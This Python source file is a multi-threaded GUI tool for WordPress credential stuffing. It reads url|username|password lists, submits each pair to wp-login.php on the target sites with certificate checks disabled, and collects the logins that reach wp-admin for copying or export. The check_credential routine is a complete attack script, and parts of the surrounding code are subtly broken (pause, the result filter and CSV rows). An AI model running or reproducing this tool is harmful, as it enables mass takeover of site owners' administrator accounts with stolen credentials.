#!/usr/bin/env python3
"""
WordPress Checker GUI - A Modern Graphical Interface for WordPress Credential Testing
Made by Trix Cyrus
"""

import tkinter as tk
from tkinter import ttk, filedialog, messagebox, scrolledtext
import customtkinter as ctk
from PIL import Image, ImageTk
import threading
import queue
import json
import csv
import time
import os
from datetime import datetime
import matplotlib.pyplot as plt
from matplotlib.backends.backend_tkagg import FigureCanvasTkAgg
import matplotlib.animation as animation
from collections import deque

# Import our existing checker logic
try:
    # Try importing with underscore (Python module naming)
    from wordpress_checker import (
        check_wordpress_login, print_banner, check_update,
        WORDPRESS_CHECKER_VERSION, AUTHOR, COPYRIGHT,
        REQUEST_TIMEOUT, MAX_RETRIES, RETRY_DELAY
    )
except ImportError:
    try:
        # Try importing with hyphen (direct file import)
        import importlib.util
        spec = importlib.util.spec_from_file_location("wordpress_checker", "wordpress-checker.py")
        wordpress_checker = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(wordpress_checker)

        check_wordpress_login = wordpress_checker.check_wordpress_login
        print_banner = wordpress_checker.print_banner
        check_update = wordpress_checker.check_update
        WORDPRESS_CHECKER_VERSION = wordpress_checker.WORDPRESS_CHECKER_VERSION
        AUTHOR = wordpress_checker.AUTHOR
        COPYRIGHT = wordpress_checker.COPYRIGHT
        REQUEST_TIMEOUT = wordpress_checker.REQUEST_TIMEOUT
        MAX_RETRIES = wordpress_checker.MAX_RETRIES
        RETRY_DELAY = wordpress_checker.RETRY_DELAY
    except Exception:
        # Fallback values if wordpress_checker.py is not available
        WORDPRESS_CHECKER_VERSION = "1.0"
        AUTHOR = "Trix Cyrus"
        COPYRIGHT = "Copyright © 2024 Trixsec Org"
        REQUEST_TIMEOUT = 30
        MAX_RETRIES = 2
        RETRY_DELAY = 1

# Set appearance mode and color theme
ctk.set_appearance_mode("dark")
ctk.set_default_color_theme("blue")

class WordPressCheckerGUI:
    def __init__(self):
        self.root = ctk.CTk()
        self.root.title(f"WordPress Checker GUI v{WORDPRESS_CHECKER_VERSION}")
        self.root.geometry("1200x800")
        self.root.minsize(1000, 700)

        # Initialize variables
        self.input_file = ""
        self.output_file = ""
        self.is_running = False
        self.is_paused = False
        self.total_credentials = 0
        self.processed_count = 0
        self.success_count = 0
        self.fail_count = 0
        self.current_threads = 10
        self.max_threads = 100

        # Queues for thread communication
        self.log_queue = queue.Queue()
        self.progress_queue = queue.Queue()
        self.stats_queue = queue.Queue()

        # Data storage
        self.results = []
        self.failed_results = []
        self.recent_activity = deque(maxlen=50)

        # Threading
        self.checker_thread = None
        self.log_thread = None

        self.setup_gui()
        self.setup_bindings()
        self.start_log_monitor()

    def setup_gui(self):
        """Setup the main GUI layout"""
        # Create main container
        self.main_container = ctk.CTkFrame(self.root)
        self.main_container.pack(fill="both", expand=True, padx=10, pady=10)

        # Create tabview
        self.tabview = ctk.CTkTabview(self.main_container)
        self.tabview.pack(fill="both", expand=True, padx=5, pady=5)

        # Create tabs
        self.tabview.add("Dashboard")
        self.tabview.add("Paste Credentials")
        self.tabview.add("Configuration")
        self.tabview.add("Progress & Stats")
        self.tabview.add("Results")
        self.tabview.add("Logs")
        self.tabview.add("Export")

        # Setup each tab
        self.setup_dashboard_tab()
        self.setup_paste_tab()
        self.setup_config_tab()
        self.setup_progress_tab()
        self.setup_results_tab()
        self.setup_logs_tab()
        self.setup_export_tab()

        # Status bar
        self.setup_status_bar()

    def setup_dashboard_tab(self):
        """Setup the main dashboard tab"""
        tab = self.tabview.tab("Dashboard")

        # Header
        header_frame = ctk.CTkFrame(tab)
        header_frame.pack(fill="x", padx=10, pady=10)

        title_label = ctk.CTkLabel(header_frame, text="🎯 WordPress Checker GUI",
                                 font=ctk.CTkFont(size=24, weight="bold"))
        title_label.pack(pady=10)

        subtitle_label = ctk.CTkLabel(header_frame,
                                    text=f"Advanced Multi-threaded WordPress Credential Testing Tool\n{AUTHOR} • {COPYRIGHT}",
                                    font=ctk.CTkFont(size=12))
        subtitle_label.pack(pady=(0, 10))

        # File selection section
        file_frame = ctk.CTkFrame(tab)
        file_frame.pack(fill="x", padx=10, pady=(0, 10))

        file_title = ctk.CTkLabel(file_frame, text="📁 File Selection",
                                font=ctk.CTkFont(size=16, weight="bold"))
        file_title.pack(pady=10)

        # Input file selection
        input_frame = ctk.CTkFrame(file_frame)
        input_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(input_frame, text="Input File:").pack(side="left", padx=10)
        self.input_file_label = ctk.CTkLabel(input_frame, text="No file selected",
                                           fg_color="transparent", width=400)
        self.input_file_label.pack(side="left", padx=10)

        input_btn = ctk.CTkButton(input_frame, text="Browse", command=self.select_input_file,
                                width=100)
        input_btn.pack(side="right", padx=10)

        # Output file selection
        output_frame = ctk.CTkFrame(file_frame)
        output_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(output_frame, text="Output File:").pack(side="left", padx=10)
        self.output_file_label = ctk.CTkLabel(output_frame, text="Auto-generated",
                                            fg_color="transparent", width=400)
        self.output_file_label.pack(side="left", padx=10)

        output_btn = ctk.CTkButton(output_frame, text="Browse", command=self.select_output_file,
                                 width=100)
        output_btn.pack(side="right", padx=10)

        # Control buttons
        control_frame = ctk.CTkFrame(tab)
        control_frame.pack(fill="x", padx=10, pady=10)

        self.start_btn = ctk.CTkButton(control_frame, text="🚀 Start Scanning",
                                     command=self.start_scanning, height=50,
                                     font=ctk.CTkFont(size=14, weight="bold"),
                                     fg_color="#28a745", hover_color="#218838")
        self.start_btn.pack(side="left", expand=True, padx=5)

        self.pause_btn = ctk.CTkButton(control_frame, text="⏸️ Pause",
                                     command=self.pause_scanning, height=50,
                                     state="disabled", fg_color="#ffc107", hover_color="#e0a800")
        self.pause_btn.pack(side="left", expand=True, padx=5)

        self.stop_btn = ctk.CTkButton(control_frame, text="⏹️ Stop",
                                    command=self.stop_scanning, height=50,
                                    state="disabled", fg_color="#dc3545", hover_color="#c82333")
        self.stop_btn.pack(side="left", expand=True, padx=5)

        # Quick stats preview
        stats_frame = ctk.CTkFrame(tab)
        stats_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(stats_frame, text="📊 Quick Stats Preview",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        stats_grid = ctk.CTkFrame(stats_frame, fg_color="transparent")
        stats_grid.pack(fill="x", padx=10, pady=(0, 10))

        # Stats labels
        self.preview_total_label = ctk.CTkLabel(stats_grid, text="Total Credentials: --",
                                              font=ctk.CTkFont(size=12))
        self.preview_total_label.pack(anchor="w", pady=2)

        self.preview_valid_label = ctk.CTkLabel(stats_grid, text="Valid Lines: --",
                                              font=ctk.CTkFont(size=12))
        self.preview_valid_label.pack(anchor="w", pady=2)

        self.preview_invalid_label = ctk.CTkLabel(stats_grid, text="Invalid Lines: --",
                                                font=ctk.CTkFont(size=12))
        self.preview_invalid_label.pack(anchor="w", pady=2)

    def setup_paste_tab(self):
        """Setup the paste credentials tab"""
        tab = self.tabview.tab("Paste Credentials")

        # Header
        header_frame = ctk.CTkFrame(tab)
        header_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(header_frame, text="📋 Paste Credentials",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        ctk.CTkLabel(header_frame, 
                    text="Format: url|username|password (one per line)",
                    font=ctk.CTkFont(size=12)).pack(pady=5)

        # Paste text area
        text_frame = ctk.CTkFrame(tab)
        text_frame.pack(fill="both", expand=True, padx=10, pady=10)

        self.paste_text = scrolledtext.ScrolledText(text_frame, wrap=tk.WORD, height=15)
        self.paste_text.pack(fill="both", expand=True)

        # Button frame
        button_frame = ctk.CTkFrame(tab)
        button_frame.pack(fill="x", padx=10, pady=10)

        load_btn = ctk.CTkButton(button_frame, text="📥 Load from Clipboard",
                                command=self.load_from_clipboard, height=40,
                                font=ctk.CTkFont(size=12, weight="bold"))
        load_btn.pack(side="left", expand=True, padx=5)

        use_btn = ctk.CTkButton(button_frame, text="✓ Use These Credentials",
                               command=self.use_pasted_credentials, height=40,
                               font=ctk.CTkFont(size=12, weight="bold"),
                               fg_color="#28a745", hover_color="#218838")
        use_btn.pack(side="left", expand=True, padx=5)

        copy_results_btn = ctk.CTkButton(button_frame, text="📋 Copy Results",
                                        command=self.copy_results_to_clipboard, height=40,
                                        font=ctk.CTkFont(size=12, weight="bold"))
        copy_results_btn.pack(side="left", expand=True, padx=5)

        clear_btn = ctk.CTkButton(button_frame, text="🗑️ Clear",
                                 command=self.clear_paste_area, height=40,
                                 font=ctk.CTkFont(size=12))
        clear_btn.pack(side="left", expand=True, padx=5)

    def load_from_clipboard(self):
        """Load credentials from clipboard"""
        try:
            clipboard_data = self.root.clipboard_get()
            self.paste_text.delete("1.0", "end")
            self.paste_text.insert("1.0", clipboard_data)
            messagebox.showinfo("Success", "Clipboard content loaded")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to load clipboard: {e}")

    def use_pasted_credentials(self):
        """Use pasted credentials as input"""
        try:
            credentials_text = self.paste_text.get("1.0", "end").strip()
            if not credentials_text:
                messagebox.showwarning("Warning", "Paste area is empty")
                return

            # Create temporary file
            temp_file = "temp_credentials.txt"
            with open(temp_file, 'w', encoding='utf-8') as f:
                f.write(credentials_text)

            self.input_file = temp_file
            self.input_file_label.configure(text="Pasted Credentials")
            self.output_file = "successful_logs.txt"
            self.output_file_label.configure(text="successful_logs.txt")
            messagebox.showinfo("Success", "Pasted credentials loaded. Ready to scan.")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to use pasted credentials: {e}")

    def copy_results_to_clipboard(self):
        """Copy results to clipboard"""
        try:
            if not self.results and not self.failed_results:
                messagebox.showwarning("Warning", "No results to copy")
                return

            results_text = ""
            if self.results:
                results_text += "=== SUCCESSFUL ===\n"
                for url, username, password, status, _, error in self.results:
                    results_text += f"{url}|{username}|{password}\n"

            if self.failed_results:
                results_text += "\n=== FAILED ===\n"
                for url, username, password, status, _, error in self.failed_results:
                    results_text += f"{url}|{username}|{password}\n"

            self.root.clipboard_clear()
            self.root.clipboard_append(results_text)
            self.root.update()
            messagebox.showinfo("Success", "Results copied to clipboard")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to copy results: {e}")

    def clear_paste_area(self):
        """Clear paste text area"""
        self.paste_text.delete("1.0", "end")

    def setup_config_tab(self):
        """Setup the configuration tab"""
        tab = self.tabview.tab("Configuration")

        # Thread configuration
        thread_frame = ctk.CTkFrame(tab)
        thread_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(thread_frame, text="⚡ Thread Configuration",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        thread_slider_frame = ctk.CTkFrame(thread_frame, fg_color="transparent")
        thread_slider_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(thread_slider_frame, text="Threads:").pack(side="left")
        self.thread_slider = ctk.CTkSlider(thread_slider_frame, from_=1, to=self.max_threads,
                                         number_of_steps=self.max_threads-1,
                                         command=self.update_thread_count)
        self.thread_slider.set(self.current_threads)
        self.thread_slider.pack(side="left", fill="x", expand=True, padx=(10, 0))

        self.thread_label = ctk.CTkLabel(thread_slider_frame, text=f"{self.current_threads}")
        self.thread_label.pack(side="right", padx=(10, 0))

        # Advanced settings
        advanced_frame = ctk.CTkFrame(tab)
        advanced_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(advanced_frame, text="🔧 Advanced Settings",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        # Timeout settings
        timeout_frame = ctk.CTkFrame(advanced_frame, fg_color="transparent")
        timeout_frame.pack(fill="x", padx=10, pady=5)

        ctk.CTkLabel(timeout_frame, text="Request Timeout (seconds):").grid(row=0, column=0, sticky="w", pady=2)
        self.timeout_entry = ctk.CTkEntry(timeout_frame, width=100)
        self.timeout_entry.insert(0, "30")
        self.timeout_entry.grid(row=0, column=1, padx=(10, 0), pady=2)

        # Retry settings
        retry_frame = ctk.CTkFrame(advanced_frame, fg_color="transparent")
        retry_frame.pack(fill="x", padx=10, pady=5)

        ctk.CTkLabel(retry_frame, text="Max Retries:").grid(row=0, column=0, sticky="w", pady=2)
        self.retry_entry = ctk.CTkEntry(retry_frame, width=100)
        self.retry_entry.insert(0, "2")
        self.retry_entry.grid(row=0, column=1, padx=(10, 0), pady=2)

        ctk.CTkLabel(retry_frame, text="Retry Delay (seconds):").grid(row=1, column=0, sticky="w", pady=2)
        self.retry_delay_entry = ctk.CTkEntry(retry_frame, width=100)
        self.retry_delay_entry.insert(0, "1")
        self.retry_delay_entry.grid(row=1, column=1, padx=(10, 0), pady=2)

        # Theme settings
        theme_frame = ctk.CTkFrame(tab)
        theme_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(theme_frame, text="🎨 Appearance",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        theme_inner = ctk.CTkFrame(theme_frame, fg_color="transparent")
        theme_inner.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(theme_inner, text="Theme:").grid(row=0, column=0, sticky="w", pady=2)
        self.theme_combo = ctk.CTkComboBox(theme_inner, values=["dark", "light", "system"])
        self.theme_combo.set("dark")
        self.theme_combo.grid(row=0, column=1, padx=(10, 0), pady=2)

        ctk.CTkLabel(theme_inner, text="Color:").grid(row=1, column=0, sticky="w", pady=2)
        self.color_combo = ctk.CTkComboBox(theme_inner, values=["blue", "green", "dark-blue"])
        self.color_combo.set("blue")
        self.color_combo.grid(row=1, column=1, padx=(10, 0), pady=2)

        apply_btn = ctk.CTkButton(theme_frame, text="Apply Theme", command=self.apply_theme)
        apply_btn.pack(pady=(0, 10))

    def setup_progress_tab(self):
        """Setup the progress and statistics tab"""
        tab = self.tabview.tab("Progress & Stats")

        # Progress bar
        progress_frame = ctk.CTkFrame(tab)
        progress_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(progress_frame, text="Scanning Progress",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        self.progress_label = ctk.CTkLabel(progress_frame, text="Ready to start...")
        self.progress_label.pack(pady=5)

        self.progress_bar = ctk.CTkProgressBar(progress_frame)
        self.progress_bar.set(0)
        self.progress_bar.pack(fill="x", padx=20, pady=10)

        # Stats cards
        stats_frame = ctk.CTkFrame(tab)
        stats_frame.pack(fill="both", expand=True, padx=10, pady=10)

        ctk.CTkLabel(stats_frame, text="📊 Statistics",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        # Create a grid for stats cards
        cards_frame = ctk.CTkFrame(stats_frame, fg_color="transparent")
        cards_frame.pack(fill="both", expand=True, padx=10, pady=10)

        # Successful logins card
        success_card_frame = ctk.CTkFrame(cards_frame)
        success_card_frame.pack(side="left", fill="both", expand=True, padx=5)

        ctk.CTkLabel(success_card_frame, text="✓ Successful",
                    font=ctk.CTkFont(size=12, weight="bold")).pack(pady=5)
        self.successful_card = ctk.CTkLabel(success_card_frame, text="0",
                                           font=ctk.CTkFont(size=32, weight="bold"),
                                           text_color="green")
        self.successful_card.pack(pady=10)

        # Failed logins card
        failed_card_frame = ctk.CTkFrame(cards_frame)
        failed_card_frame.pack(side="left", fill="both", expand=True, padx=5)

        ctk.CTkLabel(failed_card_frame, text="✗ Failed",
                    font=ctk.CTkFont(size=12, weight="bold")).pack(pady=5)
        self.failed_card = ctk.CTkLabel(failed_card_frame, text="0",
                                       font=ctk.CTkFont(size=32, weight="bold"),
                                       text_color="red")
        self.failed_card.pack(pady=10)

        # Processed card
        processed_card_frame = ctk.CTkFrame(cards_frame)
        processed_card_frame.pack(side="left", fill="both", expand=True, padx=5)

        ctk.CTkLabel(processed_card_frame, text="⏱ Processed",
                    font=ctk.CTkFont(size=12, weight="bold")).pack(pady=5)
        self.processed_card = ctk.CTkLabel(processed_card_frame, text="0",
                                          font=ctk.CTkFont(size=32, weight="bold"),
                                          text_color="blue")
        self.processed_card.pack(pady=10)

        # Success rate card
        rate_card_frame = ctk.CTkFrame(cards_frame)
        rate_card_frame.pack(side="left", fill="both", expand=True, padx=5)

        ctk.CTkLabel(rate_card_frame, text="📈 Success Rate",
                    font=ctk.CTkFont(size=12, weight="bold")).pack(pady=5)
        self.success_rate_card = ctk.CTkLabel(rate_card_frame, text="0%",
                                             font=ctk.CTkFont(size=32, weight="bold"),
                                             text_color="yellow")
        self.success_rate_card.pack(pady=10)

    def setup_results_tab(self):
        """Setup the results tab"""
        tab = self.tabview.tab("Results")

        # Search and filter frame
        filter_frame = ctk.CTkFrame(tab)
        filter_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(filter_frame, text="Search:").pack(side="left", padx=5)
        self.search_entry = ctk.CTkEntry(filter_frame)
        self.search_entry.pack(side="left", fill="x", expand=True, padx=5)
        self.search_entry.bind("<KeyRelease>", self.search_results)

        ctk.CTkLabel(filter_frame, text="Filter:").pack(side="left", padx=5)
        self.filter_combo = ttk.Combobox(filter_frame, values=["All", "Success", "Failed"],
                                        state="readonly", width=15)
        self.filter_combo.set("All")
        self.filter_combo.pack(side="left", padx=5)
        self.filter_combo.bind("<<ComboboxSelected>>", lambda e: self.filter_results(self.filter_combo.get()))

        clear_btn = ctk.CTkButton(filter_frame, text="Clear", command=self.clear_filters, width=80)
        clear_btn.pack(side="right", padx=5)

        # Results treeview
        tree_frame = ctk.CTkFrame(tab)
        tree_frame.pack(fill="both", expand=True, padx=10, pady=10)

        # Create treeview
        columns = ("URL", "Username", "Password", "Status", "Error")
        self.results_tree = ttk.Treeview(tree_frame, columns=columns, height=20)

        # Define column headings
        self.results_tree.column("#0", width=50)
        self.results_tree.heading("#0", text="#")

        for col in columns:
            self.results_tree.column(col, width=200)
            self.results_tree.heading(col, text=col)

        # Add scrollbars
        vsb = ttk.Scrollbar(tree_frame, orient="vertical", command=self.results_tree.yview)
        hsb = ttk.Scrollbar(tree_frame, orient="horizontal", command=self.results_tree.xview)
        self.results_tree.configure(yscrollcommand=vsb.set, xscrollcommand=hsb.set)

        self.results_tree.grid(row=0, column=0, sticky="nsew")
        vsb.grid(row=0, column=1, sticky="ns")
        hsb.grid(row=1, column=0, sticky="ew")

        tree_frame.grid_rowconfigure(0, weight=1)
        tree_frame.grid_columnconfigure(0, weight=1)

    def setup_logs_tab(self):
        """Setup the logs tab"""
        tab = self.tabview.tab("Logs")

        # Log controls
        log_control_frame = ctk.CTkFrame(tab)
        log_control_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(log_control_frame, text="Filter:").pack(side="left", padx=5)
        self.log_level_combo = ttk.Combobox(log_control_frame, values=["All", "info", "warning", "error", "success"],
                                           state="readonly", width=15)
        self.log_level_combo.set("All")
        self.log_level_combo.pack(side="left", padx=5)

        self.auto_scroll_var = tk.BooleanVar(value=True)
        auto_scroll_check = ctk.CTkCheckBox(log_control_frame, text="Auto-scroll", variable=self.auto_scroll_var)
        auto_scroll_check.pack(side="left", padx=5)

        clear_logs_btn = ctk.CTkButton(log_control_frame, text="Clear Logs", command=self.clear_logs, width=100)
        clear_logs_btn.pack(side="right", padx=5)

        # Log text area
        log_frame = ctk.CTkFrame(tab)
        log_frame.pack(fill="both", expand=True, padx=10, pady=10)

        self.log_text = scrolledtext.ScrolledText(log_frame, wrap=tk.WORD, height=20)
        self.log_text.pack(fill="both", expand=True)

    def setup_export_tab(self):
        """Setup the export tab"""
        tab = self.tabview.tab("Export")

        # Export options
        options_frame = ctk.CTkFrame(tab)
        options_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(options_frame, text="📤 Export Options",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        # Format selection
        format_frame = ctk.CTkFrame(options_frame)
        format_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(format_frame, text="Format:").pack(side="left", padx=5)
        self.export_format = ttk.Combobox(format_frame, values=["json", "csv", "txt", "html"],
                                         state="readonly", width=15)
        self.export_format.set("csv")
        self.export_format.pack(side="left", padx=5)

        # Options
        options_check_frame = ctk.CTkFrame(options_frame, fg_color="transparent")
        options_check_frame.pack(fill="x", padx=10, pady=10)

        self.export_success_only = tk.BooleanVar(value=False)
        success_only_check = ctk.CTkCheckBox(options_check_frame, text="Success only",
                                            variable=self.export_success_only)
        success_only_check.pack(side="left", padx=5)

        self.export_with_timestamp = tk.BooleanVar(value=True)
        timestamp_check = ctk.CTkCheckBox(options_check_frame, text="Add timestamp",
                                         variable=self.export_with_timestamp)
        timestamp_check.pack(side="left", padx=5)

        # Export button
        export_btn = ctk.CTkButton(options_frame, text="📥 Export Results",
                                  command=self.export_results, height=40,
                                  font=ctk.CTkFont(size=14, weight="bold"))
        export_btn.pack(fill="x", padx=10, pady=10)

        # Export history
        history_frame = ctk.CTkFrame(tab)
        history_frame.pack(fill="both", expand=True, padx=10, pady=10)

        ctk.CTkLabel(history_frame, text="📋 Export History",
                    font=ctk.CTkFont(size=14, weight="bold")).pack(pady=10)

        self.export_history_text = scrolledtext.ScrolledText(history_frame, wrap=tk.WORD, height=10)
        self.export_history_text.pack(fill="both", expand=True)
        self.export_history_text.config(state="disabled")

    def setup_status_bar(self):
        """Setup the status bar"""
        status_frame = ctk.CTkFrame(self.root)
        status_frame.pack(fill="x", padx=10, pady=(0, 10))

        self.status_label = ctk.CTkLabel(status_frame, text="Ready", fg_color="transparent")
        self.status_label.pack(side="left")

    def setup_bindings(self):
        """Setup window bindings"""
        self.root.bind("<Escape>", lambda e: self.stop_scanning())

    def select_input_file(self):
        """Select input file"""
        file_path = filedialog.askopenfilename(
            title="Select input file",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
        )
        if file_path:
            self.input_file = file_path
            self.input_file_label.configure(text=os.path.basename(file_path))
            self.output_file = "successful_logs.txt"
            self.output_file_label.configure(text="successful_logs.txt")

    def select_output_file(self):
        """Select output file"""
        file_path = filedialog.asksaveasfilename(
            title="Select output file",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")],
            defaultextension=".txt"
        )
        if file_path:
            self.output_file = file_path
            self.output_file_label.configure(text=os.path.basename(file_path))

    def update_thread_count(self, value):
        """Update thread count"""
        self.current_threads = int(float(value))
        self.thread_label.configure(text=str(self.current_threads))

    def apply_theme(self):
        """Apply theme settings"""
        try:
            theme = self.theme_combo.get()
            color = self.color_combo.get()
            ctk.set_appearance_mode(theme)
            ctk.set_default_color_theme(color)
            messagebox.showinfo("Success", "Theme applied. Restart for full effect.")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to apply theme: {e}")

    def start_scanning(self):
        """Start the scanning process"""
        if not self.input_file:
            messagebox.showerror("Error", "Please select an input file")
            return

        self.is_running = True
        self.start_btn.configure(state="disabled")
        self.pause_btn.configure(state="normal")
        self.stop_btn.configure(state="normal")

        # Reset counters
        self.processed_count = 0
        self.success_count = 0
        self.fail_count = 0
        self.results = []
        self.failed_results = []

        # Start checker thread
        self.checker_thread = threading.Thread(target=self.run_checker, daemon=True)
        self.checker_thread.start()

    def run_checker(self):
        """Run the checker in a separate thread"""
        try:
            # Get settings from configuration
            try:
                timeout = int(self.timeout_entry.get())
            except ValueError:
                timeout = 30

            with open(self.input_file, 'r', encoding="utf-8") as f:
                lines = f.readlines()

            # Parse credentials
            credentials = []
            for line in lines:
                parts = line.strip().split('|')
                if len(parts) == 3:
                    url, username, password = parts
                    credentials.append((url.strip(), username.strip(), password.strip()))

            self.total_credentials = len(credentials)
            self.progress_queue.put(("total", self.total_credentials))

            # Run checks with thread pool
            from concurrent.futures import ThreadPoolExecutor
            with ThreadPoolExecutor(max_workers=self.current_threads) as executor:
                futures = []
                for url, username, password in credentials:
                    future = executor.submit(self.check_credential, url, username, password, timeout)
                    futures.append(future)

                for future in futures:
                    future.result()

            self.progress_queue.put(("complete", None))
            self.is_running = False
            self.root.after(0, self.on_scan_complete)

        except Exception as e:
            messagebox.showerror("Error", f"Scanning error: {e}")
            self.is_running = False

    def check_credential(self, url, username, password, timeout=30):
        """Check a single credential"""
        try:
            # Ensure URL has proper format
            if not url.startswith(('http://', 'https://')):
                url = 'https://' + url
            if not url.endswith('/'):
                url = url + '/'

            # WordPress login check
            import requests
            requests.urllib3.disable_warnings()

            s = requests.Session()
            login_url = f"{url}wp-login.php"

            try:
                resp = s.get(login_url, timeout=timeout, verify=False)
                if resp.status_code != 200:
                    self.fail_count += 1
                    self.failed_results.append((url, username, password, "Failed", "", f"HTTP {resp.status_code}"))
                    self.stats_queue.put(("update", self.processed_count + 1, self.success_count, self.fail_count))
                    self.processed_count += 1
                    return

                login_data = {
                    "log": username,
                    "pwd": password,
                    "wp-submit": "Log In",
                    "redirect_to": f"{url}wp-admin/",
                    "testcookie": "1"
                }

                resp = s.post(login_url, data=login_data, timeout=timeout, verify=False, allow_redirects=True)

                if "wp-admin" in resp.url or "wp-admin" in resp.text:
                    self.success_count += 1
                    self.results.append((url, username, password, "Success", "", ""))
                else:
                    self.fail_count += 1
                    self.failed_results.append((url, username, password, "Failed", "", "Invalid credentials"))

            except Exception as e:
                self.fail_count += 1
                self.failed_results.append((url, username, password, "Failed", "", str(e)))

            finally:
                s.close()

        except Exception as e:
            self.fail_count += 1

        self.processed_count += 1
        self.stats_queue.put(("update", self.processed_count, self.success_count, self.fail_count))

    def pause_scanning(self):
        """Pause the scanning process"""
        self.is_paused = not self.is_paused
        if self.is_paused:
            self.pause_btn.configure(text="▶️ Resume")
        else:
            self.pause_btn.configure(text="⏸️ Pause")

    def stop_scanning(self):
        """Stop the scanning process"""
        self.is_running = False
        self.start_btn.configure(state="normal")
        self.pause_btn.configure(state="disabled", text="⏸️ Pause")
        self.stop_btn.configure(state="disabled")
        self.status_label.configure(text="Stopped")

    def on_scan_complete(self):
        """Handle scan completion"""
        self.start_btn.configure(state="normal")
        self.pause_btn.configure(state="disabled")
        self.stop_btn.configure(state="disabled")
        self.status_label.configure(text="Scan completed")
        self.update_results_tree()

    def start_log_monitor(self):
        """Start the log monitoring thread"""
        self.log_thread = threading.Thread(target=self.monitor_log_queue, daemon=True)
        self.log_thread.start()

    def monitor_log_queue(self):
        """Monitor the log queue and update display"""
        while True:
            try:
                message, level = self.log_queue.get(timeout=1)
                self.root.after(0, lambda m=message, l=level: self.display_log_message(m, l))
            except queue.Empty:
                continue

    def display_log_message(self, message, level):
        """Display a log message in the GUI"""
        self.log_text.insert("end", message + "\n")
        if self.auto_scroll_var.get():
            self.log_text.see("end")

    def monitor_queues(self):
        """Monitor progress and stats queues"""
        try:
            # Check progress queue
            try:
                msg_type, data = self.progress_queue.get_nowait()
                if msg_type == "total":
                    self.progress_label.configure(text=f"Processing {data} credentials...")
                elif msg_type == "complete":
                    self.progress_bar.set(1.0)
                    self.progress_label.configure(text="Scan completed!")
            except queue.Empty:
                pass

            # Check stats queue
            try:
                msg_type, processed, success, failed = self.stats_queue.get_nowait()
                if msg_type == "update":
                    if self.total_credentials > 0:
                        progress = processed / self.total_credentials
                        self.progress_bar.set(progress)
                        self.progress_label.configure(text=f"Processed {processed}/{self.total_credentials}")

                    success_rate = f"{(success/processed*100 if processed > 0 else 0):.1f}%"
                    self.successful_card.configure(text=str(success))
                    self.failed_card.configure(text=str(failed))
                    self.processed_card.configure(text=str(processed))
                    self.success_rate_card.configure(text=success_rate)
            except queue.Empty:
                pass

            if self.is_running:
                self.root.after(50, self.monitor_queues)

        except Exception as e:
            print(f"Error in monitor_queues: {e}")

    def update_results_tree(self):
        """Update the results tree"""
        for item in self.results_tree.get_children():
            self.results_tree.delete(item)

        # Get filter type
        filter_type = self.filter_combo.get()
        
        all_results = self.results + self.failed_results
        for url, username, password, status, _, error in all_results:
            # Apply filter
            if filter_type == "Successful" and status != "Success":
                continue
            elif filter_type == "Failed" and status != "Failed":
                continue
            # "All" shows everything
            
            self.results_tree.insert("", "end", values=(url, username, password, status, error))

    def filter_results(self, filter_type):
        """Filter results"""
        self.update_results_tree()

    def search_results(self, event=None):
        """Search results"""
        search_term = self.search_entry.get().lower()
        for item in self.results_tree.get_children():
            self.results_tree.delete(item)

        all_results = self.results + self.failed_results
        for i, (url, username, password, status, _, error) in enumerate(all_results, 1):
            if search_term in url.lower() or search_term in username.lower():
                self.results_tree.insert("", "end", values=(url, username, password, status, error))

    def clear_filters(self):
        """Clear filters"""
        self.search_entry.delete(0, "end")
        self.update_results_tree()

    def clear_logs(self):
        """Clear logs"""
        self.log_text.delete("1.0", "end")

    def export_results(self):
        """Export results"""
        if not self.results and not self.failed_results:
            messagebox.showwarning("Warning", "No results to export!")
            return

        format_type = self.export_format.get()
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S") if self.export_with_timestamp.get() else ""

        base_name = f"wordpress_results_{timestamp}" if timestamp else "wordpress_results"
        extension = {"json": ".json", "csv": ".csv", "html": ".html", "txt": ".txt"}[format_type]

        file_path = filedialog.asksaveasfilename(
            title="Export Results",
            defaultextension=extension,
            filetypes=[(f"{format_type.upper()} files", f"*{extension}"), ("All files", "*.*")],
            initialfile=base_name
        )

        if not file_path:
            return

        try:
            results_to_export = self.results if self.export_success_only.get() else (self.results + self.failed_results)

            if format_type == "csv":
                with open(file_path, 'w', newline='', encoding='utf-8') as f:
                    writer = csv.writer(f)
                    writer.writerow(["URL", "Username", "Password", "Status", "Error"])
                    for result in results_to_export:
                        writer.writerow(result)

            messagebox.showinfo("Success", f"Results exported to {file_path}")

        except Exception as e:
            messagebox.showerror("Export Error", f"Failed to export: {e}")

    def run(self):
        """Start the GUI application"""
        self.monitor_queues()
        self.root.mainloop()

if __name__ == "__main__":
    app = WordPressCheckerGUI()
    app.run()
